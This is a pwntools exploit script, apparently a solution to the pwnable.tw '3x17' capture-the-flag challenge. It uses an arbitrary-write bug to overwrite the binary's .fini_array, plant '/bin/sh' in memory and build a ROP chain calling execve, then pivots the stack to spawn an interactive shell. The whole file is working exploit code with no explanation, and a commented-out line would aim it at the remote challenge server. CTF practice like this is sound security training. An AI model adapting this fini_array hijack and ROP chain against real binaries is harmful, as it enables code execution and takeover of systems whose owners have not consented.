from pwn import *


context.binary = ELF('./3x17')
context.terminal = ['tmux', 'splitw', '-h']

io = gdb.debug('./3x17', gdbscript='''
    # b *0x0000000000402988
    # b *0x0000000000401BDC
    # b *0x0000000000401c4b
''')
#io = remote("chall.pwnable.tw", 10105)

def arb_write(addr, data):
    io.recvuntil(b'addr:')
    io.send(str(int(addr)).encode())
    io.recvuntil(b"data:")
    io.send(data + (24-len(data))*b"A") # pad with junk

fini_array = 0x00000000004B40F0
fini_function = 0x0000000000402960
main_addr = 0x0000000000401B6D
arb_write(fini_array, p64(fini_function) + p64(main_addr) + b'A'*8)

log.success("OVERWROTE FINI_ARRAY")



binsh = 0x00000000004B7E87 # random addr
arb_write(binsh, b"/bin/sh\x00")

LEAVE_RET = 0x0000000000401c4b

offs = 16
def push(ptr1, ptr2, ptr3):
    global fini_array
    global offs
    arb_write(fini_array+offs, p64(ptr1)+p64(ptr2)+p64(ptr3))
    offs += 24
        
#input("now ctrl c and start stepping instructions lil bro") 

push(
    binsh,
    0x0000000000406c30, #POP RSI
    0x0
)
push(
     #zero out rsi 
    0x0000000000446e35, # POP RDX
    0x0,
    0x000000000041e4af # POP RAX
)
push(
    59, # EXECVE
    0x00000000004022b4, # SYSCALL
    0x0
)

arb_write(fini_array, p64(LEAVE_RET)+p64(0x0000000000401696)+p64(binsh))
io.interactive()